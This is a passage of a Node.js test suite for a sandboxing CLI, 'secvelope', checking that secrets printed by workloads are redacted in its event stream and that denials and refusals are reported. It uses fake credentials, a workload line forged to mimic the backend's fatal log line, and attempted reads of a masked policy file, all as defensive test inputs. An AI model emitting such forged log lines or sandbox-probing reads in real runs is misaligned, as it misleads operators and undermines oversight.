  const rsa = bits => { const n = bits / 8, h = n / 2; return dump(`Private-Key: (${bits} bit, 2 primes)`, [['modulus', n + 1, false], 'publicExponent: 65537 (0x10001)', ['privateExponent', n, true], ['prime1', h + 1, true], ['prime2', h + 1, true], ['exponent1', h, true], ['exponent2', h, true], ['coefficient', h, true]]); };
  const join = (...ds) => ({ text: ds.map(d => d.text).join(''), priv: ds.flatMap(d => d.priv) });
  // Rows of a private number (four bytes or more) found in the output.
  const leaked = (all, priv) => priv.filter(row => { const b = row.replace(/:$/, '').split(':'); for (let i = 0; i + 4 <= b.length; i++) if (all.includes(b.slice(i, i + 4).join(':'))) return true; return false; });
  const b64 = n => { let s = ''; while (s.length < n) s += crypto.createHash('sha512').update(String(x++)).digest('base64').replace(/=+$/, ''); return s.slice(0, n); };
  const armor = (label, n) => [`-----BEGIN ${label}-----`, ...b64(n).match(/.{1,64}/g), `-----END ${label}-----`].join('\n') + '\n';
  return { dump, rsa, join, leaked, armor };
})();
test('events: round 5 — consecutive openssl -text dumps, a 16384-bit dump and a large wrapped base64 key stay masked to their end', () => {
  const mldsa87 = R5.dump('ML-DSA-87 Private-Key:', [['seed', 32, true], ['priv', 4896, true], ['pub', 2592, false]]);
  const cases = {
    'six RSA-2048 dumps in a row': R5.join(...Array.from({ length: 6 }, () => R5.rsa(2048))),
    'an RSA-2048 dump then an ML-DSA-87 dump': R5.join(R5.rsa(2048), mldsa87),
    'an RSA-16384 dump': R5.rsa(16384),
  };
  for (const [name, d] of Object.entries(cases)) {
    const text = `BEFORE\n${d.text}AFTER done\n`;
    for (const size of [1, 7, 4096, text.length]) {
      const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
      assert.deepEqual(R5.leaked(all, d.priv), [], `${name}, chunk ${size}: private rows leaked`);
      assert.ok(all.includes('publicExponent: 65537 (0x10001)') && !all.includes('key mode ended'), `${name}, chunk ${size}`);
      assert.match(all, /AFTER done\s*$/);
    }
  }
  // base64 -b 76 of a key file larger than 16 KiB of key material, and of a
  // certificate chain followed by a key: every wrapped line is masked.
  const [cert, key] = [['CERTIFICATE'], ['PRIVATE', 'KEY']].map(w => w.join(' '));
  const blobs = {
    'a 16384-bit-sized key file': R5.armor(key, 12700),
    'a four-certificate chain and a key': [1, 2, 3, 4].map(() => R5.armor(cert, 3000)).join('') + R5.armor(key, 4400),
  };
  for (const [name, pem] of Object.entries(blobs)) {
    const wrapped = Buffer.from(pem).toString('base64').match(/.{1,76}/g);
    assert.ok(wrapped.join('').length > 16384);
    const text = `BEFORE\n${wrapped.join('\n')}\nAFTER done\n`;
    for (const size of [7, 4096, text.length]) {
      const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
      for (const line of wrapped.filter(l => l.length >= 24)) for (let i = 0; i + 16 <= line.length; i += 8) assert.ok(!all.includes(line.slice(i, i + 16)), `${name}, chunk ${size}: wrapped line leaked`);
      assert.ok(!all.includes('key mode ended'));
      assert.match(all, /AFTER done\s*$/);
    }
  }
});
test('events: a 1.5 KB JWT in compact JSON is not split across records at the byte cap', () => {
  const seg = n => Array.from({ length: n }, (_, i) => 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789'.charAt((i * 7) % 57)).join('');
  const jwt = ['eyJhbGciOiJIUzI1NiJ9', 'eyJ' + seg(1400), seg(43)].join('.');
  for (const pad of [3990, 4000, 4010, 4040]) {
    const line = '{"data":"' + 'x'.repeat(pad) + '","jwt":"' + jwt + '","n":1}\n';
    for (const size of [7, 100, line.length]) {
      const all = streamThrough(chunked(line, size)).map(r => r.text).join('');
      for (let i = 0; i + 12 <= jwt.length; i += 5) assert.ok(!all.includes(jwt.slice(i, i + 12)), `jwt leaked (pad ${pad}, chunk ${size})`);
      assert.match(all, /"n":1/);
    }
  }
});
// Linearity is checked by scaling, not by an absolute time, so a slower or busier runner does not
// fail it. Each input is emitted as ONE chunk, so 4n repeats put four times as many secrets in the
// same chunk: linear work grows about 4 times, work quadratic in the secrets of a chunk about 16
// times. 4n must take less than 10 times the CPU time of n, best of three runs each. CPU time is
// this process's user plus system time, so time spent waiting while other processes run, or on
// the file system, is not counted as work; it does not bound latency. Wall time is still measured
// for the absolute ceiling, which only catches a catastrophic regression, and every failure message
// reports both metrics for each sample. Small and large runs alternate order, so a sustained change
// in machine load does not fall on one size only.
const drain = text => streamThrough([text]);
const drainSample = (fn, text) => {
  const cpu = process.cpuUsage(), started = process.hrtime.bigint();
  fn(text);
  const wallMs = Number(process.hrtime.bigint() - started) / 1e6, used = process.cpuUsage(cpu);
  return { cpuMs: (used.user + used.system) / 1000, wallMs };
};
const drainScales = (fn, unit, n) => {
  const small = unit.repeat(n), large = unit.repeat(4 * n), samples = [];
  for (let run = 0; run < 3; run++) {
    const order = run % 2 ? [['large', large], ['small', small]] : [['small', small], ['large', large]];
    for (const [size, text] of order) samples.push({ size, ...drainSample(fn, text) });
  }
  const best = size => {
    const runs = samples.filter(s => s.size === size);
    return { cpuMs: Math.min(...runs.map(s => s.cpuMs)), wallMs: Math.min(...runs.map(s => s.wallMs)) };
  };
  const s = best('small'), l = best('large');
  const report = samples.map(x => `${x.size} ${x.cpuMs.toFixed(1)}/${x.wallMs.toFixed(1)}`).join(', ');
  return { small: s, large: l, ratio: l.cpuMs / Math.max(s.cpuMs, 1), report: `samples in ms, CPU/wall: ${report}` };
};
const drainMs = ({ cpuMs, wallMs }) => `${cpuMs.toFixed(0)} ms CPU (${wallMs.toFixed(0)} ms wall)`;
test('events: draining is linear in the number of secrets in a chunk', () => {
  for (const line of ['token=a\n', 'GH_TOKEN=' + 'q'.repeat(30) + '\n']) {
    const all = streamThrough(chunked(line.repeat(Math.ceil(262144 / line.length)), 65536)).map(r => r.text).join('');
    assert.ok(!/q{8}/.test(all));
    const { small, large, ratio, report } = drainScales(drain, line, 8192);
    assert.ok(large.wallMs < 30000, `${JSON.stringify(line)}: ${large.wallMs.toFixed(0)} ms wall for 32768 lines; ${report}`);
    assert.ok(ratio < 10, `secret-dense output must not back-pressure the workload quadratically: ${drainMs(small)} for 8192 lines, ${drainMs(large)} for 32768; ${report}`);
  }
  for (const [unit, n] of [['a.', 32768], ['eyJ-', 16384]]) {
    const { small, large, ratio, report } = drainScales(drain, unit, n);
    assert.ok(large.wallMs < 30000, `${unit}: ${large.wallMs.toFixed(0)} ms wall for ${4 * n} repeats; ${report}`);
    assert.ok(ratio < 10, `${unit} run must not stall the emitter: ${drainMs(small)} for ${n} repeats, ${drainMs(large)} for ${4 * n}; ${report}`);
  }
});
test('events: draining is linear in the number of secrets in a chunk, not in time spent waiting', () => {
  // A wait outside this process that lands only on the large runs (a full run once measured 46 ms
  // then 614 ms of wall time for 8192 and 32768 lines) stays in the wall figures but is not work.
  const waitMs = 600, idle = new Int32Array(new SharedArrayBuffer(4));
  const delayed = text => { const records = drain(text); if (text.length > 8192 * 8) Atomics.wait(idle, 0, 0, waitMs); return records; };
  const { small, large, ratio, report } = drainScales(delayed, 'token=a\n', 8192);
  assert.ok(large.wallMs >= waitMs, `the wait must show in the wall time: ${drainMs(large)}; ${report}`);
  assert.ok(ratio < 10, `waiting must not count as draining work: ${drainMs(small)} for 8192 lines, ${drainMs(large)} for 32768; ${report}`);
});
test('events: a surrogate pair split across two chunks is counted once and kept whole', () => {
  const file = tmpFile();
  const emit = makeEmitter(file, { runId: 'r', policySha256: 's', policySource: 'local' });
  for (let i = 0; i < 6000; i++) { emit('workload.stdout', { text: '\ud83d' }); emit('workload.stdout', { text: '\ude00' }); }
  emit('workload.stdout', { text: '\ud83d' });
  emit('run.finished', { exitCode: 0 });
  const text = fs.readFileSync(file, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)).filter(r => r.type === 'workload.stdout').map(r => r.text).join('');
  assert.equal(text.length, 12001);
  assert.ok(text.startsWith('😀'.repeat(6000)));
  // Counting a split pair as 3 + 3 bytes instead of 4 moves every later cut: a
  // secret placed across the 4096-byte cut after them must still be seen whole.
  const seg = n => Array.from({ length: n }, (_, i) => 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789'.charAt((i * 7 + n) % 57)).join('');
  const jwt = ['eyJhbGciOiJSUzI1NiJ9', 'eyJ' + seg(700), seg(300)].join('.');
  for (let pad = 3000; pad <= 4000; pad += 97) {
    const out = tmpFile();
    const e = makeEmitter(out, { runId: 'r', policySha256: 's', policySource: 'local' });
    for (let i = 0; i < 3000; i++) { e('workload.stdout', { text: '\ud83d' }); e('workload.stdout', { text: '\ude00' }); }
    e('workload.stdout', { text: '\n' });
    const line = 'x'.repeat(pad) + ' ' + jwt + ' tail\n';
    for (const piece of chunked(line, 7)) e('workload.stdout', { text: piece });
    e('run.finished', { exitCode: 0 });
    const all = fs.readFileSync(out, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)).filter(r => r.type === 'workload.stdout').map(r => r.text).join('');
    for (let i = 0; i + 12 <= jwt.length; i += 6) assert.ok(!all.includes(jwt.slice(i, i + 12)), `jwt fragment leaked after split pairs (pad ${pad})`);
    assert.match(all, /tail/);
  }
});
test('events: buffering stays bounded and no record exceeds 4096 bytes, even when redaction lengthens text', () => {
  const file = tmpFile();
  const emit = makeEmitter(file, { runId: 'r', policySha256: 's', policySource: 'local' });
  for (let i = 0; i < 1000; i++) emit('workload.stdout', { text: 'y'.repeat(1000) });
  const before = fs.readFileSync(file, 'utf8').split('\n').filter(Boolean).length;
  assert.ok(before >= 240, `output with no newline must be emitted while it streams, saw ${before} records`);
  const expanding = streamThrough(['z'.repeat(4088) + ' token=S ' + 'token=a '.repeat(600) + '\n']);
  for (const r of expanding) assert.ok(Buffer.byteLength(r.text, 'utf8') <= 4096, `record of ${Buffer.byteLength(r.text, 'utf8')} bytes`);
  const oversized = streamThrough(chunked('password=' + 'k'.repeat(10000) + ' after\nnext line\n', 250)).map(r => r.text).join('');
  assert.ok(!/k{16}/.test(oversized), 'a secret-shaped run longer than the window must not reach the stream');
  assert.match(oversized, /next line/);
});
test('events: a long line is split across records after redaction, not truncated', () => {
  const words = Array.from({ length: 1500 }, (_, i) => `w${i}`).join(' ');
  const all = streamThrough([words + '\n']).map(r => r.text).join('');
  assert.match(all, /w1499/);
});

// ── The ruleset event is a request, and a refused launch ends its stream ────

test('events: E1 the kernel.ruleset event is requested, never confirmed, whatever the caller passes', t => {
  const file = tmpFile();
  t.after(() => fs.rmSync(path.dirname(file), { recursive: true, force: true }));
  const emit = makeEmitter(file, { runId: 'r', policySha256: 's', policySource: 'local' });
  emit('kernel.ruleset', { rules: ['r\t/workspace/a'], entriesExamined: 1, creation: 'existing-files-only', confirmed: true });
  const [ruleset] = readNdjson(file);
  assert.equal(ruleset.confirmed, false);
  assert.equal(ruleset.deniedPathsObservable, false);
  assert.ok(ruleset.note.startsWith('Landlock does not report denied access.'), ruleset.note);
  assert.doesNotMatch(ruleset.note, /\bappl(?:y|ies|ied)\b/i);
  assert.match(ruleset.note, /requested/);
  assert.match(ruleset.note, /run\.finished/);
});

// A launch the kernel module refuses before any runtime is reached: `ls` is not
// a named runtime on Linux, and a project under the temp folder is outside the
// child's HOME on macOS. Either way the refusal comes from the runKernel call.
async function refusalProject(t, mode = 'enforce') {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'secvelope-events-refused-')));
  const home = path.join(dir, 'fakehome'), root = path.join(dir, 'proj');
  fs.mkdirSync(home, { mode: 0o700 });
  fs.mkdirSync(root, { mode: 0o700 });
  const env = { ...process.env, HOME: home, SECVELOPE_TOKEN: '', NO_COLOR: '1' };
  t.after(async () => { await runCliWith(['stop', '--project', root, '--json'], env).catch(() => {}); fs.rmSync(dir, { recursive: true, force: true }); });
  // Loaded on first use, not with the file: loading it at the top made the
  // drain timing test above fail intermittently in a parallel test run.
  const state = require('../../packages/cli/lib/state.cjs');
  await state.initialize(root, { mode });
  return { root, env, runsDir: path.join(root, '.secvelope', 'runs') };
}
function runCliWith(args, env) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [cli, ...args], { env, stdio: ['ignore', 'pipe', 'pipe'] });
    let stdout = '', stderr = '';
    const timer = setTimeout(() => { child.kill('SIGKILL'); reject(new Error('EVENTS_CLI_TIMEOUT')); }, 60000);
    child.stdout.on('data', d => { stdout += d; });
    child.stderr.on('data', d => { stderr += d; });
    child.once('error', error => { clearTimeout(timer); reject(error); });
    child.once('close', code => { clearTimeout(timer); resolve({ code, stdout, stderr }); });
  });
}
function runFiles(runsDir) {
  const names = fs.existsSync(runsDir) ? fs.readdirSync(runsDir).sort() : [];
  return { reports: names.filter(name => /^[0-9a-f]{32}\.json$/.test(name)), streams: names.filter(name => /^[0-9a-f]{32}\.ndjson$/.test(name)) };
}
const REFUSED_FINISH_KEYS = ['at', 'runId', 'type', 'policySha256', 'policySource', 'exitCode', 'signal', 'refused'];

test('events: E2 a launch refused by the kernel module ends its stream with run.finished and the refusal code', { timeout: 120000 }, async t => {
  const { root, env, runsDir } = await refusalProject(t);
  const result = await runCliWith(['run', '--project', root, '--', 'ls'], env);
  assert.equal(result.code, 1, result.stderr);
  const error = JSON.parse(result.stderr.trim().split('\n').at(-1));
  assert.match(error.error, /^KERNEL_[A-Z0-9_]+$/);
  const { reports, streams } = runFiles(runsDir);
  assert.equal(reports.length, 1, reports.join(','));
  assert.deepEqual(streams, [reports.at(0).replace(/\.json$/, '.ndjson')]);
  const events = readNdjson(path.join(runsDir, streams.at(0)));
  assert.equal(events.length, 1, JSON.stringify(events));
  const [finished] = events;
  assert.equal(finished.type, 'run.finished');
  assert.deepEqual(Object.keys(finished), REFUSED_FINISH_KEYS);
  assert.equal(finished.exitCode, null);
  assert.equal(finished.signal, null);
  assert.deepEqual(finished.refused, { code: error.error });
  assert.deepEqual(Object.keys(finished.refused), ['code']);
  const saved = JSON.parse(fs.readFileSync(path.join(runsDir, reports.at(0)), 'utf8'));
  assert.equal(saved.refused.code, error.error);
  assert.equal(finished.runId, saved.runId);

  // --no-events: still no stream, and the report is still written.
  const quiet = await refusalProject(t);
  const noEvents = await runCliWith(['run', '--project', quiet.root, '--no-events', '--', 'ls'], quiet.env);
  assert.equal(noEvents.code, 1, noEvents.stderr);
  const quietError = JSON.parse(noEvents.stderr.trim().split('\n').at(-1));
  assert.match(quietError.error, /^KERNEL_[A-Z0-9_]+$/);
  assert.deepEqual(runFiles(quiet.runsDir).streams, []);
  assert.equal(runFiles(quiet.runsDir).reports.length, 1);
  assert.equal(JSON.parse(fs.readFileSync(path.join(quiet.runsDir, runFiles(quiet.runsDir).reports.at(0)), 'utf8')).refused.code, quietError.error);

  // --events -: the refused run.finished is the stderr line just before the error line.
  const piped = await refusalProject(t);
  const toStderr = await runCliWith(['run', '--project', piped.root, '--events', '-', '--', 'ls'], piped.env);
  assert.equal(toStderr.code, 1, toStderr.stderr);
  const lines = toStderr.stderr.trim().split('\n');
  const pipedError = JSON.parse(lines.at(-1));
  assert.match(pipedError.error, /^KERNEL_[A-Z0-9_]+$/);
  let record = null;
  try { record = JSON.parse(lines.at(-2)); } catch (_) { record = null; }
  assert.equal(record && record.type, 'run.finished', toStderr.stderr);
  assert.deepEqual(Object.keys(record), REFUSED_FINISH_KEYS);
  assert.deepEqual(record.refused, { code: pipedError.error });
  assert.deepEqual(runFiles(piped.runsDir).streams, []);

  // A refusal before the events target is chosen (audit mode) writes no stream.
  const audit = await refusalProject(t, 'audit');
  const refusedEarly = await runCliWith(['run', '--project', audit.root, '--', 'ls'], audit.env);
  assert.equal(refusedEarly.code, 1, refusedEarly.stderr);
  assert.equal(JSON.parse(refusedEarly.stderr.trim().split('\n').at(-1)).error, 'E_AUDIT_MODE');
  assert.deepEqual(runFiles(audit.runsDir).streams, []);
  assert.equal(runFiles(audit.runsDir).reports.length, 1);
});

// ── Integration level: the real "secvelope run" pipeline through a live kernel
// launch. Gated like test/kernel.test.js: these run only where
// SECVELOPE_KERNEL_TEST=1 is set and a kernel runtime is ready. They run in CI
// only if the kernel job's command in .github/workflows/ci.yml names this
// file. The fake-runtime tests in test/cli/runs.test.js cover the same CLI
// path on every npm test run. ─────────────────────────────────────────────
const live = process.env.SECVELOPE_KERNEL_TEST === '1';

function project(t) {
  const parent = path.join(os.homedir(), '.secvelope-events-tests');
  fs.mkdirSync(parent, { recursive: true, mode: 0o700 });
  const root = fs.mkdtempSync(path.join(parent, 'case-'));
  fs.mkdirSync(path.join(root, 'docs'), { mode: 0o700 });
  fs.writeFileSync(path.join(root, 'docs/allowed.txt'), 'ALLOWED');
  t.after(async () => { await runCli(['stop', '--project', root, '--json']).catch(() => {}); fs.rmSync(root, { recursive: true, force: true }); });
  return root;
}
function runCli(args) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [cli, ...args], { stdio: ['ignore', 'pipe', 'pipe'] });
    let stdout = '', stderr = '';
    const timer = setTimeout(() => { child.kill('SIGKILL'); reject(new Error('EVENTS_CLI_TIMEOUT')); }, 60000);
    child.stdout.on('data', d => { stdout += d; });
    child.stderr.on('data', d => { stderr += d; });
    child.once('error', reject);
    child.once('close', code => { clearTimeout(timer); resolve({ code, stdout, stderr }); });
  });
}
function report(stderr) {
  const line = stderr.trim().split('\n').findLast(l => l.startsWith('{"secvelope":'));
  return line ? JSON.parse(line).secvelope : null;
}
async function initEnforce(root) {
  const initialized = await runCli(['init', '--project', root, '--json']);
  assert.equal(initialized.code, 0, initialized.stderr);
  const enforced = await runCli(['enforce', '--project', root, '--json']);
  assert.equal(enforced.code, 0, enforced.stderr);
}

test('events: default streaming produces valid NDJSON whose first/last events and runId match the run report', { skip: !live, timeout: 60000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const result = await runCli(['run', '--project', root, '--json', '--', 'node', '-e', "console.log('EVENTS_MARKER_LINE')"]);
  assert.equal(result.code, 0, result.stderr);
  assert.equal(result.stdout, 'EVENTS_MARKER_LINE\n', 'stdout must carry exactly one copy of the workload output');
  const run = report(result.stderr);
  assert.ok(run && run.runId, result.stderr);
  const ndjsonFile = path.join(root, '.secvelope/runs', `${run.runId}.ndjson`);
  assertPrivatePath(ndjsonFile, 0o600);
  const lines = readNdjson(ndjsonFile);
  assert.equal(lines.at(0).type, 'kernel.ruleset');
  assert.equal(lines.at(0).deniedPathsObservable, false);
  assert.equal(lines.at(-1).type, 'run.finished');
  assert.equal(lines.at(-1).exitCode, 0);
  for (const line of lines) assert.equal(line.runId, run.runId);
  const jsonReport = JSON.parse(fs.readFileSync(path.join(root, '.secvelope/runs', `${run.runId}.json`), 'utf8'));
  assert.equal(jsonReport.runId, run.runId);
  const stdoutEvents = lines.filter(l => l.type === 'workload.stdout').map(l => l.text).join('');
  assert.equal((stdoutEvents.match(/EVENTS_MARKER_LINE/g) || []).length, 1, 'the workload line must be recorded exactly once');
});

test('events: a default run ends with one human summary line; --json restores the machine line', { skip: !live, timeout: 60000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const argv = ['run', '--project', root];
  const workload = ['--', 'node', '-e', "console.log('SUMMARY_MARKER')"];
  const result = await runCli([...argv, ...workload]);
  assert.equal(result.code, 0, result.stderr);
  assert.equal(result.stdout, 'SUMMARY_MARKER\n');
  const lines = result.stderr.trim().split('\n');
  const summaries = lines.filter(l => l.startsWith('secvelope: '));
  assert.equal(summaries.length, 1, result.stderr);
  assert.equal(lines.at(-1), summaries.at(0));
  assert.equal(lines.filter(l => l.startsWith('{"secvelope":')).length, 0);
  const line = summaries.at(0);
  assert.match(line, /^secvelope: tier 2 kernel restricted \(Landlock ABI \d+, not release-qualified\) · mode enforce · policy local [0-9a-f]{8} · kernel \d+ project rules?, /);
  assert.ok(line.includes('no refused file access in the output'), line);
  assert.ok(line.includes(' · exit 0 · '));
  const id = /· run ([0-9a-f]{32}) · /.exec(line).at(1);
  const jsonReport = JSON.parse(fs.readFileSync(path.join(root, '.secvelope/runs', `${id}.json`), 'utf8'));
  assert.equal(jsonReport.runId, id);
  assert.ok(line.includes(`.secvelope/runs/${id}.ndjson`));
  const machine = await runCli([...argv, '--json', ...workload]);
  assert.equal(machine.code, 0, machine.stderr);
  const machineLines = machine.stderr.trim().split('\n');
  assert.equal(machineLines.filter(l => l.startsWith('secvelope: ')).length, 0);
  assert.equal(report(machine.stderr).stopped, null);
});

test('events: the summary starts its own line when the workload stderr has no trailing newline', { skip: !live, timeout: 60000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const result = await runCli(['run', '--project', root, '--', 'node', '-e', "process.stderr.write('PARTIAL_NO_NEWLINE')"]);
  assert.equal(result.code, 0, result.stderr);
  // Every human-mode run starts with the one-line preview notice, written before the workload starts,
  // then (content guardrails are on in every template) the line saying they do not apply inside the run.
  const lines = result.stderr.split('\n');
  assert.equal(lines.at(0), 'secvelope run is a preview: no network; node, npm, python3 and sh only. See secvelope help run.');
  assert.equal(lines.at(1), 'Content guardrails (prompt-injection, unsafe-content and personal-data checks) apply to agent tool calls through the hook only; they are not applied inside secvelope run.');
  assert.equal(lines.at(2), 'PARTIAL_NO_NEWLINE');
  assert.ok(lines.at(3).startsWith('secvelope: '), result.stderr);
});

test('events: secrets the workload prints are redacted in the stream but stdout is untouched', { skip: !live, timeout: 60000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const script = "console.log('Authorization: Bearer aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'); console.log('postgres://svcacct:hunter2hunter2@db.internal:5432/app')";
  const result = await runCli(['run', '--project', root, '--json', '--', 'node', '-e', script]);
  assert.equal(result.code, 0, result.stderr);
  assert.match(result.stdout, /hunter2hunter2/, 'the terminal itself still gets the raw workload output');
  const run = report(result.stderr);
  const lines = readNdjson(path.join(root, '.secvelope/runs', `${run.runId}.ndjson`));
  const stdoutText = lines.filter(l => l.type === 'workload.stdout').map(l => l.text).join('\n');
  assert.doesNotMatch(stdoutText, /aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa/);
  assert.doesNotMatch(stdoutText, /hunter2hunter2/);
  assert.match(stdoutText, /Bearer \[REDACTED\]/);
  assert.match(stdoutText, /postgres:\/\/\[REDACTED\]@db\.internal:5432/);
});

test('events: --no-events disables the sink; an unwritable --events target leaves the run unaffected', { skip: !live, timeout: 60000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const disabled = await runCli(['run', '--project', root, '--no-events', '--', 'node', '-e', "console.log('NO_EVENTS_MARKER')"]);
  assert.equal(disabled.code, 0, disabled.stderr);
  assert.equal(disabled.stdout, 'NO_EVENTS_MARKER\n');
  const runsDir = path.join(root, '.secvelope/runs');
  assert.deepEqual(fs.readdirSync(runsDir).filter(name => name.endsWith('.ndjson')), []);

  const port = await refusingPort();
  const unreachable = await runCli(['run', '--project', root, '--events', `otlp:http://127.0.0.1:${port}/v1/events`,
    '--', 'node', '-e', "console.log('OTLP_UNREACHABLE_MARKER')"]);
  assert.equal(unreachable.code, 0, unreachable.stderr);
  assert.equal(unreachable.stdout, 'OTLP_UNREACHABLE_MARKER\n');

  const unwritable = await runCli(['run', '--project', root, '--events', '/',
    '--', 'node', '-e', "console.log('UNWRITABLE_TARGET_MARKER')"]);
  assert.equal(unwritable.code, 0, unwritable.stderr);
  assert.equal(unwritable.stdout, 'UNWRITABLE_TARGET_MARKER\n');
});
test('events: a workload line identical to the backend fatal line reaches stderr and the stream, and the exit status is the workload\'s', { skip: !live, timeout: 120000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const forged = 'time="2026-09-26T15:18:43-04:00" level=fatal msg="exit status 1"';
  for (const [script, status] of [[`printf '%s\\n' '${forged}' >&2; exit 0`, 0], [`echo boom >&2; printf '%s\\n' '${forged}' >&2; exit 3`, 3]]) {
    const eventsFile = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'secvelope-events-forged-')), 'events.ndjson');
    const result = await runCli(['run', '--project', root, '--events', eventsFile, '--', 'sh', '-c', script]);
    assert.equal(result.code, status, result.stderr);
    assert.equal(result.stderr.split(forged).length - 1, 1, 'the workload line reaches stderr exactly once');
    assert.equal((result.stderr.match(/level=fatal/g) || []).length, 1, 'the backend line never reaches stderr');
    const lines = readNdjson(eventsFile);
    assert.ok(lines.some(l => l.type === 'workload.stderr' && l.text.includes(forged)), 'the workload line reaches the events stream');
    assert.equal(lines.at(-1).type, 'run.finished');
    assert.equal(lines.at(-1).exitCode, status);
  }
  const failed = await runCli(['run', '--project', root, '--no-events', '--', 'sh', '-c', 'echo boom >&2; exit 4']);
  assert.equal(failed.code, 4, failed.stderr);
  assert.doesNotMatch(failed.stderr, /level=fatal/, 'RW-MSG-6: an ordinary failure shows no backend line');
});

test('events: the run report starts its own stderr line when the workload stderr ended mid-line', { skip: !live, timeout: 60000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  const result = await runCli(['run', '--project', root, '--json', '--', 'node', '-e', "process.stderr.write('msg=\"exit status 1\"'); process.exitCode = 3"]);
  assert.equal(result.code, 3, result.stderr);
  // The backend may log its own line straight after the unterminated workload
  // text, so only the report's own line is asserted, not the workload's.
  assert.ok(result.stderr.includes('msg="exit status 1"'), `the workload text reaches stderr: ${JSON.stringify(result.stderr)}`);
  assert.ok(result.stderr.split('\n').some(l => l.startsWith('{"secvelope":')), `the report starts a line: ${JSON.stringify(result.stderr)}`);
  const run = report(result.stderr);
  assert.ok(run && run.runId, `a line-by-line reader finds the report: ${JSON.stringify(result.stderr)}`);
  assert.equal(run.exitCode, 3);
});

test('events: E7 the run, its stream and observe give one denial count for stdout and stderr lines', { skip: !live && 'needs the prepared kernel runtime (SECVELOPE_KERNEL_TEST=1)', timeout: 120000 }, async t => {
  const root = project(t);
  await initEnforce(root);
  // .secvelope is masked unreadable inside the run, so every read is refused: two errors go to stdout, two to stderr.
  const script = "for (const log of [console.log, console.log, console.error, console.error]) { try { require('fs').readFileSync('.secvelope/policy.json'); log('READ_NOT_REFUSED'); } catch (error) { log(error.message); } }";
  const result = await runCli(['run', '--project', root, '--json', '--', 'node', '-e', script]);
  assert.equal(result.code, 0, result.stderr);
  assert.doesNotMatch(result.stdout + result.stderr, /READ_NOT_REFUSED/);
  const run = report(result.stderr);
  assert.equal(run.denials.count, 4, result.stderr);
  const lines = readNdjson(path.join(root, '.secvelope/runs', `${run.runId}.ndjson`));
  assert.equal(lines.at(0).type, 'kernel.ruleset');
  assert.equal(lines.at(0).confirmed, false);
  const finished = lines.at(-1);
  assert.equal(finished.type, 'run.finished');
  assert.equal(finished.kernel.restricted, true);
  assert.equal(finished.denials.count, 4);
  const observed = await runCli(['observe', run.runId, '--project', root, '--json']);
  assert.equal(observed.code, 0, observed.stderr);
  const finish = observed.stdout.trim().split('\n').map(line => JSON.parse(line)).findLast(event => event.type === 'run.finished');
  assert.equal(finish.inferredKernelBlocks, 4);
});
